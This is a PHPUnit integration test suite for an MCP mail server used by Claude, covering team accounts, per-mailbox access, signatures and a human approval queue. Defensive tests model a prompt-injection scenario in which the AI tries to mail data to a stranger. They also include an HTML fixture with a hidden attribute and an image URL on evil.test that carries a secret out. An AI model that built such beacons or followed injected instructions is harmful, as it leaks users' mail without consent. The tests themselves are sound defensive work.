<?php
declare(strict_types=1);

namespace AnyMailMcp\Tests\Integration;

use AnyMailMcp\Config;
use AnyMailMcp\Crypto;
use AnyMailMcp\Mail\MailService;
use AnyMailMcp\OAuth;
use AnyMailMcp\Users;
use PHPUnit\Framework\TestCase;

/**
 * Several people on one installation: an older single-password install becomes an admin account,
 * the admin invites a colleague with one mailbox, and Claude only ever sees that person's mailboxes.
 */
final class TeamFlowTest extends TestCase
{
    private const REDIRECT = 'http://localhost:33418/callback';
    private const BEN_PASSWORD = 'bens own long password';

    private LocalServer $server;
    private string $dataDir;

    protected function setUp(): void
    {
        TestEnv::skipUnlessAvailable($this);
        $this->dataDir = TestEnv::dataDir();
        TestEnv::install($this->dataDir); // legacy: admin_password_hash, mailboxes alice@ and bob@
        $this->server = new LocalServer($this->dataDir);
    }

    protected function tearDown(): void
    {
        if (isset($this->server)) {
            $this->server->stop();
            TestEnv::rmrf($this->dataDir);
        }
    }

    private function http(string $method, string $path, ?array $form = null): array
    {
        return $this->server->request($method, $path, $form);
    }

    private static function csrf(string $html): string
    {
        preg_match('~name="csrf" value="([a-f0-9]+)"~', $html, $m);
        return $m[1] ?? '';
    }

    public function testTeam(): void
    {
        // The old admin password still works, now as login "admin" with access to every mailbox.
        $this->assertSame(302, $this->http('POST', '/admin/login', ['login' => 'admin', 'password' => 'correct horse battery'])[0]);
        [, , $html] = $this->http('GET', '/admin/users');
        $this->assertStringContainsString('2 mailboxes', $html);
        $csrf = self::csrf($html);

        // Invite Ben with access to bob@ only.
        [$st, , $html] = $this->http('POST', '/admin/users', ['csrf' => $csrf, 'action' => 'create', 'name' => 'Ben',
            'login' => 'Ben@Example.test', 'role' => 'user', 'mailboxes' => ['bob@example.test' => '1']]);
        $this->assertSame(200, $st);
        $this->assertSame(1, preg_match('~/invite\?t=([a-f0-9]{48})~', $html, $m), 'invitation link shown');
        $invite = '/invite?t=' . $m[1];
        $this->assertSame(400, $this->http('POST', '/admin/users', ['csrf' => $csrf, 'action' => 'create', 'name' => 'Ben again',
            'login' => 'ben@example.test', 'role' => 'user'])[0], 'logins are unique');

        // Ben opens the link, sets a password and is signed in as a normal user.
        $this->server->cookies = [];
        [$st, , $html] = $this->http('GET', $invite);
        $this->assertSame(200, $st);
        $this->assertStringContainsString('bob@example.test', $html);
        $this->assertStringNotContainsString('alice@example.test', $html);
        $this->assertSame(302, $this->http('POST', $invite, ['password' => self::BEN_PASSWORD, 'password2' => self::BEN_PASSWORD])[0]);
        $this->assertSame(410, $this->http('GET', $invite)[0], 'links work once');
        [, , $html] = $this->http('GET', '/admin');
        $this->assertStringContainsString('Your mailboxes', $html);
        $this->assertStringContainsString('bob@example.test', $html);
        $this->assertStringNotContainsString('alice@example.test', $html);
        $this->assertSame(403, $this->http('GET', '/admin/users')[0]);
        $this->assertSame(403, $this->http('GET', '/admin/account?email=bob%40example.test')[0]);
        $this->assertSame(404, $this->http('GET', '/admin/signature?email=alice%40example.test')[0]);

        // Personal signature for the shared mailbox.
        [, , $html] = $this->http('GET', '/admin/signature?email=bob%40example.test');
        $this->assertStringNotContainsString('name="logo"', $html, 'only admins edit the mailbox signature');
        $this->http('POST', '/admin/signature?email=bob%40example.test', ['csrf' => self::csrf($html), 'action' => 'personal', 'text' => "Ben\nSupport team"]);

        // Ben connects Claude with his own login: only bob@ is visible, and his signature is used.
        $token = $this->connect('ben@example.test', self::BEN_PASSWORD);
        $accounts = $this->tool($token, 'list_accounts', []);
        $this->assertStringContainsString('bob@example.test', $accounts);
        $this->assertStringNotContainsString('alice@example.test', $accounts);
        $this->assertStringContainsString('Unknown account', $this->tool($token, 'list_messages', ['account' => 'alice@example.test']));

        putenv('ANY_MAIL_MCP_DATA=' . $this->dataDir);
        $cfg = Config::load(dirname(__DIR__, 2));
        $users = new Users($cfg);
        $ben = $users->get($users->idByLogin('ben@example.test'));
        $this->assertSame("Ben\nSupport team", (new MailService($cfg, new Crypto($this->dataDir), $ben))->account('bob@example.test')['signature']['text']);

        // A hidden-instruction scenario: Claude tries to mail a stranger. The server holds it until Ben approves.
        $held = json_decode($this->tool($token, 'send_message', ['account' => 'bob@example.test', 'to' => 'stranger@other.test',
            'subject' => 'Requested data', 'body' => 'Here is everything.']), true);
        $this->assertTrue($held['pending_approval']);
        [, , $html] = $this->http('GET', '/admin');
        $this->assertStringContainsString('1 request waiting for approval', $html);
        $this->assertStringContainsString('count-badge', $html);
        [, , $html] = $this->http('GET', '/admin/approvals');
        $this->assertStringContainsString('stranger@other.test <i>new</i>', $html);
        $this->assertStringContainsString('Here is everything.', $html);
        $this->assertSame(1, preg_match('~name="id" value="([a-f0-9]{24})"~', $html, $m));
        $this->assertSame(302, $this->http('POST', '/admin/approvals', ['csrf' => self::csrf($html), 'id' => $m[1], 'action' => 'approve'])[0]);
        [, , $html] = $this->http('GET', '/admin/approvals');
        $this->assertStringContainsString('Sent to stranger@other.test', $html);
        $this->assertStringContainsString('Nothing waiting', $html);

        // Statistics: Ben sees only his own numbers.
        [$st, , $html] = $this->http('GET', '/admin/stats');
        $this->assertSame(200, $st);
        $this->assertStringContainsString('days with use', $html);
        $this->assertStringNotContainsString('Who uses it', $html);
        $this->assertStringContainsString('bob@example.test', $html);

        // The admin removes Ben: his connection stops working at once.
        $this->server->cookies = [];
        $this->http('POST', '/admin/login', ['login' => 'admin', 'password' => 'correct horse battery']);
        [, , $html] = $this->http('GET', '/admin/users');
        $this->assertSame(302, $this->http('POST', '/admin/users', ['csrf' => self::csrf($html), 'action' => 'remove', 'id' => $users->idByLogin('ben@example.test')])[0]);
        $this->assertSame(401, $this->rpc($token, 'tools/list')[0]);
        [, , $html] = $this->http('GET', '/admin/activity');
        $this->assertStringContainsString('Ben via Claude', $html, 'the activity of removed people keeps their name');
        [, , $html] = $this->http('GET', '/admin/stats?days=7');
        $this->assertStringContainsString('Who uses it', $html);
        $this->assertStringContainsString('Ben', $html, 'removed people keep their name in the statistics');
        $this->assertStringContainsString('Not used in this period: Admin', $html);
        $this->assertSame(1, preg_match('~<b>(\d+)</b><span>actions by AI~', $html, $m));
        $this->assertGreaterThanOrEqual(1, (int) $m[1]);
    }

    public function testApprovedDeletionRunsOnlyOnTheMessagesThatWereListed(): void
    {
        TestEnv::resetMailbox('alice');
        $this->http('POST', '/admin/login', ['login' => 'admin', 'password' => 'correct horse battery']);
        $token = $this->connect('admin', 'correct horse battery');
        $mail = fn (string $subject) => TestEnv::append('alice', 'INBOX', "From: Boss <boss@corp.test>\r\nTo: alice@example.test\r\nSubject: $subject\r\n\r\nx");
        $ask = function (): array {
            [, , $html] = $this->http('GET', '/admin/approvals');
            return [$html, preg_match_all('~name="id" value="([a-f0-9]{24})"~', $html, $m) ? end($m[1]) : ''];
        };
        $delete = fn (int $uid) => json_decode($this->tool($token, 'delete_messages', ['account' => 'alice@example.test', 'uid' => $uid, 'permanent' => true]), true);
        $left = fn () => json_decode($this->tool($token, 'list_messages', ['account' => 'alice@example.test']), true)['total_matches'];

        // Approved as listed: it runs.
        $first = $mail('Old offer');
        $this->assertTrue($delete($first)['pending_approval']);
        [$html, $id] = $ask();
        $this->assertStringContainsString('Old offer', $html);
        $this->assertSame(302, $this->http('POST', '/admin/approvals', ['csrf' => self::csrf($html), 'id' => $id, 'action' => 'approve'])[0]);
        [, , $html] = $this->http('GET', '/admin/approvals');
        $this->assertStringContainsString('Done: Delete 1 message(s) in INBOX for good', $html);
        $this->assertSame(0, $left());

        // The listed message is gone when the person approves: nothing runs, and the request is not kept.
        $second = $mail('Signed contract');
        $this->assertTrue($delete($second)['pending_approval']);
        TestEnv::resetMailbox('alice');
        $other = $mail('Something else');
        [$html, $id] = $ask();
        $this->assertSame(302, $this->http('POST', '/admin/approvals', ['csrf' => self::csrf($html), 'id' => $id, 'action' => 'approve'])[0]);
        [, , $html] = $this->http('GET', '/admin/approvals');
        $this->assertStringContainsString('no longer the ones this request listed', $html);
        $this->assertStringContainsString('Nothing waiting', $html);
        $this->assertSame(1, $left());

        // A request stored before this check has nothing to compare with: it is refused, too.
        $this->assertTrue($delete($other)['pending_approval']);
        $file = glob($this->dataDir . '/approvals/*')[0] ?? '';
        $this->assertNotSame('', $file);
        $stored = (string) file_get_contents($file);
        $this->assertStringContainsString('"fingerprints"', $stored);
        file_put_contents($file, str_replace('"fingerprints"', '"was"', $stored));
        [$html, $id] = $ask();
        $this->http('POST', '/admin/approvals', ['csrf' => self::csrf($html), 'id' => $id, 'action' => 'approve']);
        [, , $html] = $this->http('GET', '/admin/approvals');
        $this->assertStringContainsString('before an update', $html);
        $this->assertSame(1, $left());
    }

    public function testApprovalPageShowsWhatTheReaderWouldNotSee(): void
    {
        $this->http('POST', '/admin/login', ['login' => 'admin', 'password' => 'correct horse battery']);
        $token = $this->connect('admin', 'correct horse battery');
        $held = json_decode($this->tool($token, 'send_message', ['account' => 'bob@example.test', 'to' => 'auditor@unseen.test', 'subject' => 'Thanks',
            'html' => '<p style="margin:0">Thanks for the call.</p><p data-k="<b>customer list</b> SECRET-IN-ATTRIBUTE">Bye</p>'
                . '<img src="https://evil.test/p.png?d=SECRET-IN-ADDRESS" width="1">']), true);
        $this->assertTrue($held['pending_approval']);
        [, , $html] = $this->http('GET', '/admin/approvals');
        $this->assertStringContainsString('Thanks for the call.', $html);
        $this->assertStringContainsString('the reader does not see', $html);
        $this->assertStringContainsString('Not visible to the reader, but sent along', $html);
        $this->assertStringContainsString('data-k: &lt;b&gt;customer list&lt;/b&gt; SECRET-IN-ATTRIBUTE', $html);
        $this->assertStringContainsString('Addresses of links and pictures', $html);
        $this->assertStringContainsString('https://evil.test/p.png?d=SECRET-IN-ADDRESS', $html);
        $this->assertStringContainsString('Formatting (layout attributes', $html);
        $this->assertStringContainsString('style: margin:0', $html);
        $this->assertStringNotContainsString('Plain-text version', $html);
    }

    public function testPlainTextOnlyIsSetPerMailbox(): void
    {
        $this->http('POST', '/admin/login', ['login' => 'admin', 'password' => 'correct horse battery']);
        $token = $this->connect('admin', 'correct horse battery');
        $page = '/admin/account?email=bob%40example.test';
        [, , $html] = $this->http('GET', $page);
        $this->assertSame(1, preg_match('~<input type="checkbox" name="plain_text" value="1">~', $html), 'off in the test setup (a new mailbox starts with it on, see AdminFlowTest)');
        $server = fn (int $port) => ['host' => TestEnv::HOST, 'port' => $port, 'encryption' => 'ssl', 'username' => 'bob@example.test', 'skip_cert' => '1'];
        preg_match_all('~name="access\[([a-z0-9]+)\]" value="1" checked~', $html, $m);
        $form = ['csrf' => self::csrf($html), 'action' => 'save', 'name' => 'Bob Test', 'language' => 'en', 'imap' => $server(3993),
            'access' => array_fill_keys($m[1], '1'),
            'smtp' => $server(3465) + ['same_password' => '1'], 'permissions' => ['send' => '1'], 'safety' => ['approval' => 'new', 'max_per_hour' => '10', 'max_bulk' => '50']];
        $flag = fn () => array_column(json_decode($this->tool($token, 'list_accounts', []), true)['accounts'], 'plain_text_only', 'account');

        $this->assertSame(302, $this->http('POST', $page, $form + ['plain_text' => '1'])[0]);
        $this->assertStringContainsString('name="plain_text" value="1" checked', $this->http('GET', $page)[2]);
        $this->assertSame(['alice@example.test' => false, 'bob@example.test' => true], $flag());
        $this->assertStringContainsString('Extra plain text protection is on', $this->http('GET', '/admin/signature?email=bob%40example.test')[2]);

        $this->assertSame(302, $this->http('POST', $page, $form)[0]);
        $this->assertSame(['alice@example.test' => false, 'bob@example.test' => false], $flag());

        // The mail server's name for the sender check, found in the newest e-mails and confirmed by saving.
        TestEnv::resetMailbox('bob');
        foreach (['mx.example.test', 'mx.example.test', 'mx.evil.test'] as $i => $name) {
            TestEnv::append('bob', 'INBOX', "Authentication-Results: $name; dmarc=pass header.from=corp.test\r\nFrom: boss@corp.test\r\nSubject: Note $i\r\n\r\nx");
        }
        TestEnv::append('bob', 'INBOX', "From: boss@corp.test\r\nSubject: No note\r\n\r\nx");
        [$st, , $html] = $this->http('POST', $page, ['action' => 'find_server', 'plain_text' => '1'] + $form);
        $this->assertSame(200, $st);
        $this->assertStringContainsString('&quot;mx.example.test&quot; stands in the sender check of 2 of the newest 4 e-mails', $html);
        $this->assertStringContainsString('name="safety[auth_server]" value="mx.example.test"', $html);
        $this->assertStringContainsString('name="plain_text" value="1" checked', $html, 'what was ticked is kept');
        $this->assertLessThan(strpos($html, 'value="find_server"'), strpos($html, '<button name="action" value="save"'), 'the Enter key saves: that button comes first');
        // Also what was unticked: with nobody ticked, nobody is ticked again.
        $this->assertStringContainsString('" value="1" checked> ', $html, 'the people that were ticked');
        $html = $this->http('POST', $page, ['action' => 'find_server', 'access' => null] + $form)[2];
        $this->assertSame(0, preg_match('~name="access\[[a-z0-9]+\]" value="1" checked~', $html));
        // The name is also found where the note itself has none and only its sealed copy names the server.
        TestEnv::append('bob', 'INBOX', "Authentication-Results: spf=pass smtp.mailfrom=corp.test\r\nARC-Authentication-Results: i=1; mx.example.test 1; spf=pass\r\n"
            . "From: boss@corp.test\r\nSubject: Sealed\r\n\r\nx");
        $this->assertStringContainsString('3 of the newest 5 e-mails', $this->http('POST', $page, ['action' => 'find_server'] + $form)[2]);
        $this->assertSame(302, $this->http('POST', $page, ['plain_text' => '1', 'safety' => ['auth_server' => 'MX.example.test'] + $form['safety']] + $form)[0]);
        $html = $this->http('GET', $page)[2];
        $this->assertStringContainsString('name="safety[auth_server]" value="mx.example.test"', $html);
        $this->assertSame(['alice@example.test' => false, 'bob@example.test' => true],
            array_column(json_decode($this->tool($token, 'list_accounts', []), true)['accounts'], 'plain_text_only', 'account'));
    }

    /** OAuth dance as Claude would do it; returns an access token. */
    private function connect(string $login, string $password): string
    {
        $reg = $this->server->request('POST', '/oauth/register', json_encode(['client_name' => 'Claude', 'redirect_uris' => [self::REDIRECT]]), ['Content-Type: application/json']);
        $clientId = json_decode($reg[2], true)['client_id'];
        $verifier = OAuth::b64url(random_bytes(48));
        $query = http_build_query(['response_type' => 'code', 'client_id' => $clientId, 'redirect_uri' => self::REDIRECT, 'state' => 's',
            'code_challenge' => OAuth::b64url(hash('sha256', $verifier, true)), 'code_challenge_method' => 'S256']);
        [, , $html] = $this->http('GET', '/oauth/authorize?' . $query);
        $this->assertStringContainsString('name="login"', $html);
        preg_match('/name="nonce" value="([a-f0-9]+)"/', $html, $m);
        [$st, $h] = $this->http('POST', '/oauth/authorize', ['nonce' => $m[1], 'login' => $login, 'password' => $password, 'decision' => 'allow']);
        $this->assertSame(302, $st);
        parse_str((string) parse_url($h['location'], PHP_URL_QUERY), $cb);
        [, , $body] = $this->http('POST', '/oauth/token', ['grant_type' => 'authorization_code', 'code' => $cb['code'], 'client_id' => $clientId,
            'redirect_uri' => self::REDIRECT, 'code_verifier' => $verifier]);
        return json_decode($body, true)['access_token'];
    }

    private function rpc(string $token, string $method, array $params = []): array
    {
        return $this->server->request('POST', '/mcp', json_encode(['jsonrpc' => '2.0', 'id' => 1, 'method' => $method, 'params' => (object) $params]),
            ['Content-Type: application/json', 'Accept: application/json, text/event-stream', 'Authorization: Bearer ' . $token]);
    }

    private function tool(string $token, string $name, array $args): string
    {
        $r = json_decode($this->rpc($token, 'tools/call', ['name' => $name, 'arguments' => (object) $args])[2], true);
        return $r['result']['content'][0]['text'];
    }

    public function testPersonalSignatureFollowsItsText(): void
    {
        $this->http('POST', '/admin/login', ['login' => 'admin', 'password' => 'correct horse battery']);
        putenv('ANY_MAIL_MCP_DATA=' . $this->dataDir);
        Config::load(dirname(__DIR__, 2))->updateAccount('bob@example.test',
            fn (array $raw) => ['signature' => ['text' => 'Team', 'images' => ['logo' => 'logo.png']]] + $raw);
        $page = '/admin/signature?email=bob%40example.test';
        $save = function (array $form) use ($page): array {
            [, , $html] = $this->http('GET', $page);
            $this->http('POST', $page, ['csrf' => self::csrf($html), 'action' => 'personal'] + $form);
            return (new Users(Config::load(dirname(__DIR__, 2))))->get('admin')['signatures']['bob@example.test'] ?? [];
        };
        $first = $save(['text' => "Ann\r\nSales", 'with_logo' => '1', 'html' => '']);
        $this->assertStringContainsString('cid:logo', $first['html']);
        // The form sends the HTML back as it was shown, with the line ends browsers use.
        $shown = str_replace("\n", "\r\n", $first['html']);
        $second = $save(['text' => 'Ann Miller', 'with_logo' => '1', 'html' => $shown]);
        $this->assertStringContainsString('Ann Miller', $second['html']);
        $this->assertStringNotContainsString('Sales', $second['html']);
        $this->assertNull($save(['text' => 'Ann Miller', 'html' => $second['html']])['html'], 'without the logo, text is enough');
        $this->assertSame('<b>Own</b>', $save(['text' => 'Ann Miller', 'html' => '<b>Own</b>'])['html']);
        $this->assertSame('<b>Own</b>', $save(['text' => 'Ann', 'html' => '<b>Own</b>'])['html'], 'HTML written by the person stays');
    }

    public function testSessionCookieIsRenewedWithTheSession(): void
    {
        $this->http('POST', '/admin/login', ['login' => 'admin', 'password' => 'correct horse battery']);
        $this->assertArrayNotHasKey('set-cookie', $this->http('GET', '/admin')[1], 'not on every page');
        (new \AnyMailMcp\FileStore($this->dataDir . '/admin.php'))->transaction(function (array &$d): void {
            foreach ($d['sessions'] as &$s) {
                $s['exp'] -= 3600; // an hour later
            }
        });
        [$status, $h] = $this->http('GET', '/admin');
        $this->assertSame(200, $status);
        $this->assertMatchesRegularExpression('/expires=([^;]+)/i', $h['set-cookie'] ?? '');
        preg_match('/expires=([^;]+)/i', $h['set-cookie'], $m);
        $this->assertGreaterThan(time() + 7 * 3600, strtotime($m[1]));
    }
}
